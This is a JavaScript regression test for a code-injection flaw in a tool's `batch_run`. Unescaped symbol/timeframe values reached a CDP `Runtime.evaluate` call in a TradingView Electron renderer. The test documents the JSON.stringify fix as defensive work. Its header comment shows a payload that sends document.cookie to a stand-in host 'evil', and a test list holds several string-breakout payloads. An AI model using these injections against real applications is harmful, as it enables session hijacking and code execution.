/**
 * CWE-94 — `batch_run` interpolated caller-supplied `symbol` / `timeframe`
 * UNESCAPED into a JS string literal handed to CDP `Runtime.evaluate`.
 *
 * Found 2026-08-31 by the Tier-2 review chain (Agent 1, Finding 1) reviewing
 * the CWE-22 screenshot-path batch. The defect is PRE-EXISTING — it was not
 * introduced by that batch — but it sat four lines above the code the batch
 * fixed and is a strictly worse class: a `symbol` of
 *
 *     x'); fetch('https://evil/x',{method:'POST',body:document.cookie}); //
 *
 * closed the literal and ran arbitrary JavaScript in the TradingView Electron
 * renderer with the user's logged-in session.
 *
 * Every sibling call site already escaped (`src/core/chart.js` setSymbol /
 * setTimeframe / manageIndicator use `.replace(/'/g, "\\'")`); this one never
 * did. The fix uses `JSON.stringify`, which is strictly stronger than the
 * sibling pattern: it escapes backslashes and line terminators too, so
 * `x\\'); …` and a payload containing U+2028 cannot break out either.
 */
import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { join, dirname } from 'node:path';
import { fileURLToPath } from 'node:url';

const __dirname = dirname(fileURLToPath(import.meta.url));
const read = (...p) => readFileSync(join(__dirname, '..', ...p), 'utf8');

// The caller-controlled values a `batch_run` call can carry.
const PAYLOADS = [
  "x'); fetch('https://evil/x'); //",
  "x'; alert(1); '",
  "NQ1!'))); document.title='pwned'; ((('",
  "x\\'); evil(); //",          // defeats a naive .replace(/'/g, "\\'")
  'x"); evil(); //',
  'x evil() ',        // line separators: valid JS line breaks
  "'",
  '\\',
];

// ── The planted defect: the unfixed interpolation really did break out ──────
describe('the defect this fixes — the pre-fix interpolation escapes its string literal', () => {
  // Verbatim reconstruction of the unfixed expression.
  const unfixed = (colPath, symbol) => `${colPath}.setSymbol('${symbol}')`;

  it('a crafted symbol closes the literal and appends statements', () => {
    const js = unfixed('window.API', "x'); fetch('https://evil/x'); //");
    // Parses as MORE than one call — the injected statement is real code, not
    // string content.
    assert.match(js, /\)\s*;\s*fetch\(/, 'the injected call is outside the literal');
    // And it is syntactically valid JavaScript, which is what makes it run.
    // (No wrapper: the payload's trailing `//` would comment out a closing
    // brace — itself a demonstration that the injection controls the source.)
    assert.doesNotThrow(() => new Function(`${js}\n`), 'injected payload parses as code');
  });

  it('the sibling .replace(/\'/g) pattern is ALSO defeated by a backslash', () => {
    // Documents why this fix uses JSON.stringify rather than copying the
    // sibling escape: a caller-supplied backslash escapes the escape.
    const naive = (colPath, symbol) => `${colPath}.setSymbol('${symbol.replace(/'/g, "\\'")}')`;
    const js = naive('window.API', "x\\'); evil(); //");
    assert.match(js, /\)\s*;\s*evil\(/, 'backslash defeats the naive escape');
  });
});

// ── The fix ─────────────────────────────────────────────────────────────────
describe('JSON.stringify containment', () => {
  const fixed = (colPath, symbol) => `${colPath}.setSymbol(${JSON.stringify(String(symbol))})`;

  for (const payload of PAYLOADS) {
    it(`keeps ${JSON.stringify(payload).slice(0, 42)} inside the literal`, () => {
      const js = fixed('window.API', payload);
      // The emitted source must parse, and evaluating it must hand the payload
      // through UNCHANGED as a single string argument — nothing executed.
      let received = null;
      const api = { setSymbol: (v) => { received = v; } };
      // eslint-disable-next-line no-new-func
      new Function('window', `${js}`)({ API: api });
      assert.equal(received, String(payload), 'the payload arrived as data, verbatim');
    });
  }

  it('the same containment holds for the resolution/timeframe argument', () => {
    let received = null;
    const api = { setResolution: (v) => { received = v; } };
    const js = `window.API.setResolution(${JSON.stringify(String("5'); evil(); //"))})`;
    // eslint-disable-next-line no-new-func
    new Function('window', js)({ API: api });
    assert.equal(received, "5'); evil(); //");
  });
});

// ── Source guard: the raw interpolation must not come back ──────────────────
describe('source guard — batch.js never interpolates a caller value into a JS literal', () => {
  const src = read('src', 'core', 'batch.js');

  it("the pre-fix `setSymbol('${symbol}')` form is gone", () => {
    assert.ok(!/setSymbol\('\$\{symbol\}'\)/.test(src), 'the unescaped setSymbol interpolation is back');
    assert.ok(!/setResolution\('\$\{tf\}'\)/.test(src), 'the unescaped setResolution interpolation is back');
  });

  it('both values are routed through JSON.stringify before reaching evaluate()', () => {
    assert.match(src, /const symbolLit = JSON\.stringify\(String\(symbol\)\)/);
    assert.match(src, /const tfLit = JSON\.stringify\(String\(tf\)\)/);
    assert.ok(
      src.indexOf('const symbolLit') < src.indexOf('.setSymbol(${symbolLit})'),
      'the literal must be built before it is used'
    );
  });

  it('no single-quoted ${...} interpolation survives anywhere in the file', () => {
    // Catches the whole family, not just the two known sites.
    const bad = src.match(/'\$\{[A-Za-z_$][\w$]*\}'/g) || [];
    assert.deepEqual(bad, [], `unescaped interpolations remain: ${JSON.stringify(bad)}`);
  });
});
